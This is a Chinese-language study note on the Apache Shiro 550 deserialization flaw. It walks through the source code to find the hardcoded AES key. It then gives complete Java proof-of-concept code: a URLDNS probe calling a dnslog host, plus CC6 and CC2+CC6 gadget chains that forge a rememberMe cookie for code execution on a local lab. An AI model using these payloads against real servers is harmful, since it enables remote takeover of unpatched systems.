---
title: "shiro 550"
slug: gg4h2q1ft7xydwqs
doc_id: 262334664
category: "漏洞研究"
path: "漏洞研究 / 组件 / shiro"
created: 2026-03-22 05:59
updated: 2026-07-10 06:22
words: 15043
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/gg4h2q1ft7xydwqs
---
Shiro是一个强大的安全框架，提供了认证、授权、会话管理、加密等功能。

shiro的原理比较简单，为了让浏览器重启后用户不丢失登录状态，Shiro支持将持久化信息序列化并加密后保存在Cookie的rememberMe字段中，下次读取时进行解密并反序列化。但是在shiro1.2.4版本之前内置了一个默认且固定的加密Key，导致攻击者可以伪造任意的rememberMe Cookie，进而触发反序列化漏洞

# 环境配置
## shiro环境配置
shiro环境使用的是P牛简化的一个shiro项目

[GitHub - phith0n/JavaThings: Share Things Related to Java - Java安全漫谈笔记相关内容](https://github.com/phith0n/JavaThings/tree/master?tab=readme-ov-file)

导入IDEA，添加tomcat，运行访问http://localhost:8080/login.jsp

账号密码：root/secret

## POC依赖
```java
<dependency>
            <groupId>org.apache.shiro</groupId>
            <artifactId>shiro-core</artifactId>
            <version>1.2.4</version>
        </dependency>
        <dependency>
            <groupId>org.apache.shiro</groupId>
            <artifactId>shiro-web</artifactId>
            <version>1.2.4</version>
        </dependency>

        <dependency>
            <groupId>javax.servlet</groupId>
            <artifactId>javax.servlet-api</artifactId>
            <version>3.1.0</version>
            <scope>provided</scope>
        </dependency>

        <dependency>
            <groupId>javax.servlet.jsp</groupId>
            <artifactId>jsp-api</artifactId>
            <version>2.2</version>
            <scope>provided</scope>
        </dependency>

        <!-- https://mvnrepository.com/artifact/commons-collections/commons-collections -->
        <dependency>
            <groupId>commons-collections</groupId>
            <artifactId>commons-collections</artifactId>
            <version>3.2.1</version>
        </dependency>
        <!-- https://mvnrepository.com/artifact/commons-logging/commons-logging -->
        <dependency>
            <groupId>commons-logging</groupId>
            <artifactId>commons-logging</artifactId>
            <version>1.2</version>
        </dependency>
        <dependency>
            <groupId>org.slf4j</groupId>
            <artifactId>slf4j-api</artifactId>
            <version>1.7.30</version>
        </dependency>
        <dependency>
            <groupId>org.slf4j</groupId>
            <artifactId>slf4j-simple</artifactId>
            <version>1.7.30</version>
        </dependency>
```



# 漏洞分析
Shiro1.2.4及之前的版本中，AES加密的秘钥默认硬编码在代码里的（kPH+bIxk5D2deZiIxcaaaA==），1.2.4的官方版本以上要求开发者自己设置，如果没有设置，则会动态生成![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774875229095-7483761a-50cf-4c6c-bd72-3f96a097711e.png)

可以发现，Cookie的RememberMe字段明显是经过了某种加密的。我们需要去分析它的加密过程，从而可以人为构造恶意的Cookie参数

## 解密过程
我们通过全局搜索去找Shiro包中和Cookie有关的类

最终找到<font style="color:#080808;background-color:#ffffff;">CookieRememberMeManager类，并且在getRememberedSerializedIdentity()方法中可以找到处理cookie的相关逻辑</font>

```java
    protected byte[] getRememberedSerializedIdentity(SubjectContext subjectContext) {
        if (!WebUtils.isHttp(subjectContext)) {
            if (log.isDebugEnabled()) {
                String msg = "SubjectContext argument is not an HTTP-aware instance.  This is required to obtain a servlet request and response in order to retrieve the rememberMe cookie. Returning immediately and ignoring rememberMe operation.";
                log.debug(msg);
            }

            return null;
        } else {
            WebSubjectContext wsc = (WebSubjectContext)subjectContext;
            if (this.isIdentityRemoved(wsc)) {
                return null;
            } else {
                HttpServletRequest request = WebUtils.getHttpRequest(wsc);
                HttpServletResponse response = WebUtils.getHttpResponse(wsc);
                String base64 = this.getCookie().readValue(request, response);
                if ("deleteMe".equals(base64)) {
                    return null;
                } else if (base64 != null) {
                    base64 = this.ensurePadding(base64);
                    if (log.isTraceEnabled()) {
                        log.trace("Acquired Base64 encoded identity [" + base64 + "]");
                    }

                    byte[] decoded = Base64.decode(base64);
                    if (log.isTraceEnabled()) {
                        log.trace("Base64 decoded byte array length: " + (decoded != null ? decoded.length : 0) + " bytes.");
                    }

                    return decoded;
                } else {
                    return null;
                }
            }
        }
    }
```

这里<font style="color:rgb(80, 80, 92);">先判断是否为 HTTP 请求，如果是的话，获取 cookie 中 rememberMe 的值，然后判断是否是 deleteMe，不是则判断是否是符合 base64 的编码长度，然后再对其进行 base64 解码，将解码结果返回。</font>

<font style="color:rgb(80, 80, 92);">逆向寻找有谁调用了</font><font style="color:#080808;background-color:#ffffff;">getRememberedSerializedIdentity()方法</font>

<font style="color:#080808;background-color:#ffffff;">最终找到了AbstractRememberMeManager接口的AbstractRememberMeManager()方法</font>

```java
    public PrincipalCollection getRememberedPrincipals(SubjectContext subjectContext) {
        PrincipalCollection principals = null;

        try {
            byte[] bytes = this.getRememberedSerializedIdentity(subjectContext);
            if (bytes != null && bytes.length > 0) {
                principals = this.convertBytesToPrincipals(bytes, subjectContext);
            }
        } catch (RuntimeException var4) {
            RuntimeException re = var4;
            principals = this.onRememberedPrincipalFailure(re, subjectContext);
        }

        return principals;
    }
```

在<font style="color:#080808;background-color:#ffffff;">getRememberedPrincipals()方法中，通过getRememberedSerializedIdentity()方法将请求中的Cookie拿出来，然后通过convertBytesToPrincipals()方法转换成认证信息，在convertBytesToPrincipals()方法中其会对Cookie进行decrypt解密和deserialize反序列化</font>

```java
    protected PrincipalCollection convertBytesToPrincipals(byte[] bytes, SubjectContext subjectContext) {
        if (this.getCipherService() != null) {
            bytes = this.decrypt(bytes);
        }

        return this.deserialize(bytes);
    }
```

### <font style="color:#080808;background-color:#ffffff;">decrypt解密</font>
```java
    protected byte[] decrypt(byte[] encrypted) {
        byte[] serialized = encrypted;
        CipherService cipherService = this.getCipherService();
        if (cipherService != null) {
            ByteSource byteSource = cipherService.decrypt(encrypted, this.getDecryptionCipherKey());
            serialized = byteSource.getBytes();
        }

        return serialized;
    }
```

先获取了秘钥服务，也就是实现了AOP的实现类，再通过秘钥服务的decrypt方法进行解密

decrypt方法接收一个加密数组和秘钥key，说明这是一个对称加密

跟进传入的<font style="color:#080808;background-color:#ffffff;">getDecryptionCipherKey</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774936654331-890a9b81-9000-437a-aa89-2e12d2f5a722.png)

发现通过<font style="color:#080808;background-color:#ffffff;">setDecryptionCipherKey方法进行复制，继续跟进</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774937024914-5aaa35b0-d3f6-4814-b362-8671ed68e4f5.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774937044474-52a0eae7-2ce9-4166-a50c-ecf9530f8481.png)

最终可以发现Shiro进行Cookie加密的AES算法的秘钥是一个常量值：<font style="color:#080808;background-color:#ffffff;">kPH+bIxk5D2deZiIxcaaaA==</font>

### <font style="color:#080808;background-color:#ffffff;">deserialize反序列化</font>
![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774937636541-e3221b0c-dbdf-4415-9d35-05c3f900c88f.png)

回到解密之后的反序列化分析

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774938146514-0b140ad5-a5f3-40bc-ac0b-558ebc38968c.png)

deserialize会调用serialize接口的deserialize方法，默认情况下会调用DefaultSerialize类中deserialize方法，最终调用了readObject方法，所以DefaultSerialize类是一个很好的入口类

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774938119844-68120582-bee9-4241-8656-9aa1788cac1b.png)

## 加密过程
通过断点调试去分析Cookie属性的加密过程

先在<font style="color:#080808;background-color:#ffffff;">AbstractRememberMeManager接口中的rememberIdentity方法上打个断点</font>

<font style="color:#080808;background-color:#ffffff;">正常进行登录，开始调试</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774938712051-42f31039-4749-47b5-8823-1a3c20b9946e.png)

F7跟进

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774938794383-e087eaeb-b010-4197-9b2c-dde5f60c8b52.png)

进入<font style="color:#080808;background-color:#ffffff;">convertPrincipalsToBytes()方法，这个方法和解密过程中的</font><font style="color:rgb(83, 83, 96);background-color:rgb(242, 242, 242);">convertBytesToPrincipals()</font><font style="color:rgb(83, 83, 96);">，只是将解密变成了加密，将反序列化变成了序列化</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774938919402-cc611a59-1698-4bec-8b68-1dce5e1d0a3a.png)

先跟进序列化方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774938948151-80071dc3-bf82-4589-9a53-7a47625b8d59.png)

调用了Serialize接口的serialize方法，默认依旧是DefaultSerialize类中序列化方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774939015833-564956d6-8825-4b7e-ac50-76b2b066c7ec.png)

继续回来看加密方法

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774939061158-4067d9ba-a403-4637-8174-e7b160e72468.png)

通过秘钥服务对序列化数据进行加密，通过<font style="color:#080808;background-color:#ffffff;">getEncryptionCipherKey()方法获取秘钥</font>

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774939177501-82cece92-6a23-4866-81f6-2b1859268291.png)

最终会将通过AES加密后的Cookie拿去进行Base64编码



# 漏洞利用
## URLDNS链利用
URLDNS链不依赖Commons Collections包，所以一般用于探测是否存在漏洞

根据漏洞分析可以得知，我们需要将利用链进行AES加密，然后替换掉Cookie中的RememberMe的值

+ 构造一个URLDNS链

```java
        URL url = new URL("http://3d14ceec.log.dnslog.pp.ua.");
        Class<? extends URL> clazz = url.getClass();
        HashMap<URL, Integer> hashMap = new HashMap<>();
        Field hashCodeField = clazz.getDeclaredField("hashCode");
        hashCodeField.setAccessible(true);
        hashCodeField.set(url, 1234);
        hashMap.put(url, 1);
        hashCodeField.set(url,-1);
        String payload = ccTest.serial(hashMap);
//        ccTest.unserial(payload);
```

序列化之后我们将得到的序列化字符串进行AES加密

```java
byte[] serial = Base64.getDecoder().decode(payload);
        byte[] key = Base64.getDecoder().decode("kPH+bIxk5D2deZiIxcaaaA==");
        ByteSource rememberMe = aes.encrypt(serial, key);
        System.out.println(rememberMe);
```

将生成的RememberMe字段替换掉Cookie中的RememberMe，再将JSESSIONID删除，因为存在JSESSIONID会忽略RememberMe

修改完发包之后我们就可以收到dns请求了

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774942821276-7b05b78d-ce3b-4668-84e0-3119f347c8b3.png)

## cc2结合cc6链利用
### 利用链分析
如果登录时勾选remember me，则登录成功后，请求头中会包含一个带有rememberMe字段的Cookie

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774160138190-28270d72-6be8-4718-83d8-2042d474b5bf.png)

**注意：**<font style="color:#DF2A3F;">后续实验中需要将JESSIONID字段删除</font>

之后利用cc6链构造一个payload，使用shiro默认的key进行加密，密文作为rememberMe的Cookie发送给服务端

```java
package moon5.fun;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;
import java.util.Set;

public class Test {

    public static void main(String[] args) throws Exception {

        Transformer[] transformers = new Transformer[] {
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer(
                        "getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", null}
                ),
                new InvokerTransformer(
                        "invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, null}
                ),
                new InvokerTransformer(
                        "exec",
                        new Class[]{String[].class},
                        new Object[]{new String[] {
                                "calc"
                        }}
                )
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        HashMap<Object, Object> hashMap = new HashMap<>();
        Map lazyMap = LazyMap.decorate(hashMap, new ConstantTransformer("111"));
        HashMap<Object, Object> hashMap2 = new HashMap<>();
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "aaa");
        hashMap2.put(tiedMapEntry, "test");
        lazyMap.clear();
        setValue(lazyMap, "factory", chainedTransformer);
        String payload = ccTest.serial(hashMap2);
//        ccTest.unserial(payload);

        //加密payload
        AesCipherService aes = new AesCipherService();
        byte[] payloads = Base64.getDecoder().decode(payload);
        byte[] key = Base64.getDecoder().decode("kPH+bIxk5D2deZiIxcaaaA==");
        ByteSource encrypt = aes.encrypt(payloads, key);
        System.out.println(encrypt);

    }

    private static void setValue(Object o, String fieldName, Object value) throws Exception {
        Class<?> clazz = o.getClass();
        Field field = clazz.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(o, value);
    }
}

```

将加密后的序列化payload填入rememberMe 字段中发送给服务端

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774161475931-5cf0e37e-f520-4937-89a2-b4a3c37f9358.png)

观察服务端报错日志

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774161537822-388dd346-0cdb-4575-97f1-fef81b7d4101.png)

跟进异常栈

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774161654949-3abcd26b-7370-434c-8085-e73b01798011.png)

可以看到这是一个<font style="color:#080808;background-color:#ffffff;">ObjectInputStream类的子类，并且重写了resolveClass方法，resolveClass是反序列化中用来查找类的方法，读取序列化流的时候，读到一个字符串形式的类名，需要通过这个方法来找到对应的Class对象</font>

**<font style="color:#080808;background-color:#ffffff;">ObjectinputStream类中的resolveClass方法：</font>**

```java
    protected Class<?> resolveClass(ObjectStreamClass desc)
        throws IOException, ClassNotFoundException
    {
        String name = desc.getName();
        try {
            return Class.forName(name, false, latestUserDefinedLoader());
        } catch (ClassNotFoundException ex) {
            Class<?> cl = primClasses.get(name);
            if (cl != null) {
                return cl;
            } else {
                throw ex;
            }
        }
    }
```

<font style="color:#080808;background-color:#ffffff;">ClassResolvingObjectInputStream中resolveClass用的是ClassUtils.forName，如果反序列化流中有非JDK原生的数组，则会出现无法加载类的错误，而cc6链中用到了Transformer数组</font>

### <font style="color:#080808;background-color:#ffffff;">构造无数组反序列化链</font>
我们可以通过cc2链中TemplatesImpl来构造恶意执行链，再通过Invokertransformer来调用TemImpl#newTransformer方法：

```java
TemplatesImpl templates = new TemplatesImpl();
setValue(templates, "_name", "test");
setValue(templates, "_tfactory", new TransformerFactoryImpl());
JavaClass calc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();
byte[][] byteCodes = {calc.getBytes()};
setValue(templates, "_bytecodes", byteCodes);

Transformer[] transformers = new Transformer[] {
        new ConstantTransformer(templates),
        new InvokerTransformer("newTransformer",null, null)
};

ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
chainedTransformer.transform("test");
```

但这样依旧需要用到数组，不过我们可以和cc6进行结合，利用cc6的TiedMapEntry#getValue()方法调用LazyMap.get(key)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774163148949-d7b2214a-39ee-4bcd-9b87-2eb5f118e041.png)![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774163161096-c6868273-4b20-4dad-953b-f397132fc13d.png)

可以发现这个lazyMap#get方法的参数key会被传递进transform，也就是说我们完全可以不需要ConstantTransformer，可以通过lazyMap#get方法来传递对象

```java
InvokerTransformer invokerTransformer = new InvokerTransformer("newTransformer", null, null);
invokerTransformer.transform(templates);
```

接下来我们只需要将cc2和cc6结合下，将TiedMapEntry的key值改成TemplatesImpl即可

### 完整POC
```java
package moon5.fun;

import com.sun.org.apache.bcel.internal.classfile.ClassParser;
import com.sun.org.apache.bcel.internal.classfile.JavaClass;
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;
import org.apache.shiro.crypto.AesCipherService;
import org.apache.shiro.util.ByteSource;

import java.lang.reflect.Field;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;
import java.util.Set;

public class Test {

    public static void main(String[] args) throws Exception {

        TemplatesImpl templates = new TemplatesImpl();
        setValue(templates, "_name", "test");
        setValue(templates, "_tfactory", new TransformerFactoryImpl());
        JavaClass calc = new ClassParser(Calc.class.getResourceAsStream("Calc.class"), "Calc").parse();
        byte[][] byteCodes = {calc.getBytes()};
        setValue(templates, "_bytecodes", byteCodes);

        InvokerTransformer invokerTransformer = new InvokerTransformer("newTransformer", null, null);
//        invokerTransformer.transform(templates);
        HashMap<Object, Object> map1 = new HashMap<>();
        //现将factory赋值为无害Transformer，防止提前触发
        Map lazyMap = LazyMap.decorate(map1, new ConstantTransformer("test"));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, templates);
        HashMap<Object, Object> map2 = new HashMap<>();
        map2.put(tiedMapEntry, "test");
        lazyMap.clear();
        setValue(lazyMap, "factory",invokerTransformer);
        String payload = ccTest.serial(map2);
//        ccTest.unserial(payload);

        AesCipherService aes = new AesCipherService();
        byte[] bytes = Base64.getDecoder().decode(payload);
        byte[] key = Base64.getDecoder().decode("kPH+bIxk5D2deZiIxcaaaA==");
        ByteSource encrypt = aes.encrypt(bytes, key);
        System.out.println(encrypt);

    }

    private static void setValue(Object o, String fieldName, Object value) throws Exception {
        Class<?> clazz = o.getClass();
        Field field = clazz.getDeclaredField(fieldName);
        field.setAccessible(true);
        field.set(o, value);
    }
}

```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774164920514-c117f9df-54b9-4a2b-bda5-6d51f9f54f27.png)

覆盖之前的rememberMe，成功弹出计算器

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774165109473-13a01fb8-7e99-40cb-b4d9-38d14b54d5d7.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1774165050903-bb070c90-0871-4b64-ab41-6026645eebfe.png)
